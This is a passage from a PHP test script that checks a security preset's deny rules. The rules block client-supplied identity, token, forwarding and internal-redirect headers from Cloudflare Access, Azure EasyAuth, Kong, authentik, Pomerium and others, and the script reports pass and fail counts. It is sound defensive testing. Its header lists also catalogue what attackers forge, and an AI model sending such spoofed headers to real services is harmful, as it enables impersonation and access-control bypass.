	'mark_remove_header#xexceptionfile' => 'X-Exception-File',
	'mark_remove_header#xexceptionline' => 'X-Exception-Line',
);
$round134HardOk = is_array($hardChain);
foreach ($round134Hard as $key => $attr) {
	if (!$round134HardOk
		|| !isset($hardChain['models'][$key])
		|| $hardChain['models'][$key]['attr'] !== $attr
		|| $hardChain['models'][$key]['val'] !== '.*') {
		$round134HardOk = false;
	}
}
preset_check('响应链补充剥离调试信息/PHP 版本/异常文件行号头', $round134HardOk);

$round135Poison = array(
	'secpreset_poison_xarrclientcert_v1' => 'X-ARR-ClientCert',
	'secpreset_poison_xarrclientcertchain_v1' => 'X-ARR-ClientCertChain',
	'secpreset_poison_cfaccessemail_v1' => 'Cf-Access-Authenticated-User-Email',
	'secpreset_poison_cfaccessuserid_v1' => 'Cf-Access-Authenticated-User-Id',
	'secpreset_poison_cfaccessjwt_v1' => 'Cf-Access-Jwt-Assertion',
	'secpreset_poison_xappengineemail_v1' => 'X-Appengine-User-Email',
	'secpreset_poison_xappengineuserid_v1' => 'X-Appengine-User-Id',
	'secpreset_poison_xappenginecron_v1' => 'X-Appengine-Cron',
	'secpreset_poison_xappenginequeue_v1' => 'X-Appengine-QueueName',
);
$round135PoisonOk = true;
foreach ($round135Poison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round135PoisonOk = false;
	}
}
preset_check('新增 IIS ARR/Cloudflare Access/GAE 身份与证书头拦截链（Web 请求侧）', $round135PoisonOk);

$cname = 'secpreset_poison_xazureclientip_v1';
$hname = 'X-Azure-ClientIP';
preset_check('新增 X-Azure-ClientIP 来源 IP 头合法性校验（Web）',
	isset($chains[$cname])
	&& $chains[$cname]['arr']['action'] === 'deny'
	&& isset($chains[$cname]['models']['acl_header#present'], $chains[$cname]['models']['acl_header#allow'])
	&& $chains[$cname]['models']['acl_header#present']['header'] === $hname
	&& $chains[$cname]['models']['acl_header#allow']['header'] === $hname
	&& intval($chains[$cname]['models']['acl_header#allow']['revers']) === 1
	&& strpos($chains[$cname]['models']['acl_header#allow']['val'], '^') === 0
	&& strpos($chains[$cname]['models']['acl_header#allow']['val'], '[[:space:]]*') !== false);

$round136Poison = array(
	'secpreset_poison_xmsprincipalidp_v1' => 'X-MS-CLIENT-PRINCIPAL-IDP',
	'secpreset_poison_xmsprincipalauthtyp_v1' => 'X-MS-CLIENT-PRINCIPAL-AUTH-TYP',
	'secpreset_poison_xmsprincipalauthclass_v1' => 'X-MS-CLIENT-PRINCIPAL-AUTH-CLASS',
	'secpreset_poison_xmsprincipalclaims_v1' => 'X-MS-CLIENT-PRINCIPAL-CLAIMS',
);
$round136PoisonOk = true;
foreach ($round136Poison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round136PoisonOk = false;
	}
}
preset_check('新增 Azure EasyAuth 其余身份头拦截链（Web 请求侧）', $round136PoisonOk);

$round136Ip = array(
	'secpreset_poison_xenvoyexternaladdr_v1' => 'X-Envoy-External-Address',
	'secpreset_poison_cfconnectingipv6_v1' => 'CF-Connecting-IPv6',
);
$round136IpOk = true;
foreach ($round136Ip as $cname => $hname) {
	if (!isset($chains[$cname])
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header#present'], $chains[$cname]['models']['acl_header#allow'])
		|| $chains[$cname]['models']['acl_header#present']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header#allow']['header'] !== $hname
		|| intval($chains[$cname]['models']['acl_header#allow']['revers']) !== 1
		|| strpos($chains[$cname]['models']['acl_header#allow']['val'], '^') !== 0) {
		$round136IpOk = false;
	}
}
preset_check('新增 Envoy/Cloudflare IPv6 来源 IP 头合法性校验（Web）', $round136IpOk);

$round137Poison = array(
	'secpreset_poison_xconsumerusername_v1' => 'X-Consumer-Username',
	'secpreset_poison_xconsumerid_v1' => 'X-Consumer-ID',
	'secpreset_poison_xconsumercustomid_v1' => 'X-Consumer-Custom-ID',
	'secpreset_poison_xcredentialusername_v1' => 'X-Credential-Username',
	'secpreset_poison_xcredentialidentifier_v1' => 'X-Credential-Identifier',
	'secpreset_poison_xanonymousconsumer_v1' => 'X-Anonymous-Consumer',
);
$round137PoisonOk = true;
foreach ($round137Poison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round137PoisonOk = false;
	}
}
preset_check('新增 Kong 网关消费者身份头拦截链（Web 请求侧）', $round137PoisonOk);

$round138Poison = array(
	'secpreset_poison_xmstokenaadaccess_v1' => 'X-MS-TOKEN-AAD-ACCESS-TOKEN',
	'secpreset_poison_xmstokenaadid_v1' => 'X-MS-TOKEN-AAD-ID-TOKEN',
	'secpreset_poison_xmstokenaadrefresh_v1' => 'X-MS-TOKEN-AAD-REFRESH-TOKEN',
	'secpreset_poison_xmstokenaadexpires_v1' => 'X-MS-TOKEN-AAD-EXPIRES-ON',
	'secpreset_poison_xvouchuser_v1' => 'X-Vouch-User',
	'secpreset_poison_xvouchemail_v1' => 'X-Vouch-IdP-Email',
	'secpreset_poison_xvouchgroups_v1' => 'X-Vouch-IdP-Groups',
	'secpreset_poison_xvouchaccess_v1' => 'X-Vouch-IdP-AccessToken',
	'secpreset_poison_xvouchid_v1' => 'X-Vouch-IdP-IdToken',
);
$round138PoisonOk = true;
foreach ($round138Poison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round138PoisonOk = false;
	}
}
preset_check('新增 Azure EasyAuth 令牌存储头与 Vouch Proxy 身份头拦截链（Web 请求侧）', $round138PoisonOk);

$round139Poison = array(
	'secpreset_poison_xmstokenfacebookaccess_v1' => 'X-MS-TOKEN-FACEBOOK-ACCESS-TOKEN',
	'secpreset_poison_xmstokengoogleaccess_v1' => 'X-MS-TOKEN-GOOGLE-ACCESS-TOKEN',
	'secpreset_poison_xmstokentwitteraccess_v1' => 'X-MS-TOKEN-TWITTER-ACCESS-TOKEN',
	'secpreset_poison_xmstokentwittersecret_v1' => 'X-MS-TOKEN-TWITTER-ACCESS-TOKEN-SECRET',
	'secpreset_poison_xmstokenmsaaccess_v1' => 'X-MS-TOKEN-MICROSOFTACCOUNT-ACCESS-TOKEN',
	'secpreset_poison_xmstokenmsarefresh_v1' => 'X-MS-TOKEN-MICROSOFTACCOUNT-REFRESH-TOKEN',
	'secpreset_poison_xauthentikusername_v1' => 'X-Authentik-Username',
	'secpreset_poison_xauthentikemail_v1' => 'X-Authentik-Email',
	'secpreset_poison_xauthentikgroups_v1' => 'X-Authentik-Groups',
	'secpreset_poison_xauthentikuid_v1' => 'X-Authentik-Uid',
	'secpreset_poison_xauthentikjwt_v1' => 'X-Authentik-Jwt',
	'secpreset_poison_xauthentikname_v1' => 'X-Authentik-Name',
	'secpreset_poison_xpomeriumemail_v1' => 'X-Pomerium-Authenticated-User-Email',
	'secpreset_poison_xpomeriumgroups_v1' => 'X-Pomerium-Authenticated-User-Groups',
	'secpreset_poison_xpomeriumid_v1' => 'X-Pomerium-Authenticated-User-Id',
	'secpreset_poison_xpomeriumjwt_v1' => 'X-Pomerium-Jwt-Assertion',
);
$round139PoisonOk = true;
foreach ($round139Poison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round139PoisonOk = false;
	}
}
preset_check('新增 Azure 其它 IdP 令牌与 authentik/Pomerium 代理身份头拦截链（Web 请求侧）', $round139PoisonOk);

$round140Poison = array(
	'secpreset_poison_xaccelredirect_v1' => 'X-Accel-Redirect',
	'secpreset_poison_xsendfile_v1' => 'X-Sendfile',
	'secpreset_poison_xlighttpdscheme_v1' => 'X-Lighttpd-Scheme',
	'secpreset_poison_xvercelforwarded_v1' => 'X-Vercel-Forwarded-For',
	'secpreset_poison_xvercelproxied_v1' => 'X-Vercel-Proxied-For',
	'secpreset_poison_xfwdfororiginal_v1' => 'X-Forwarded-For-Original',
	'secpreset_poison_xfwdproxy_v1' => 'X-Forwarded-Proxy',
	'secpreset_poison_xfwdby_v1' => 'X-Forwarded-By',
	'secpreset_poison_xfwdip_v1' => 'X-Forwarded-IP',
	'secpreset_poison_xfwdscriptname_v1' => 'X-Forwarded-Script-Name',
	'secpreset_poison_xfwdservername_v1' => 'X-Forwarded-Server-Name',
	'secpreset_poison_xistioattrs_v1' => 'X-Istio-Attributes',
);
$round140PoisonOk = true;
foreach ($round140Poison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round140PoisonOk = false;
	}
}
preset_check('新增内部重定向/发送文件与 Vercel/转发来源伪造头拦截链（Web 请求侧）', $round140PoisonOk);

printf("\nPHP security_preset_test: PASS=%d FAIL=%d\n", $pass, $fail);
exit($fail === 0 ? 0 : 1);
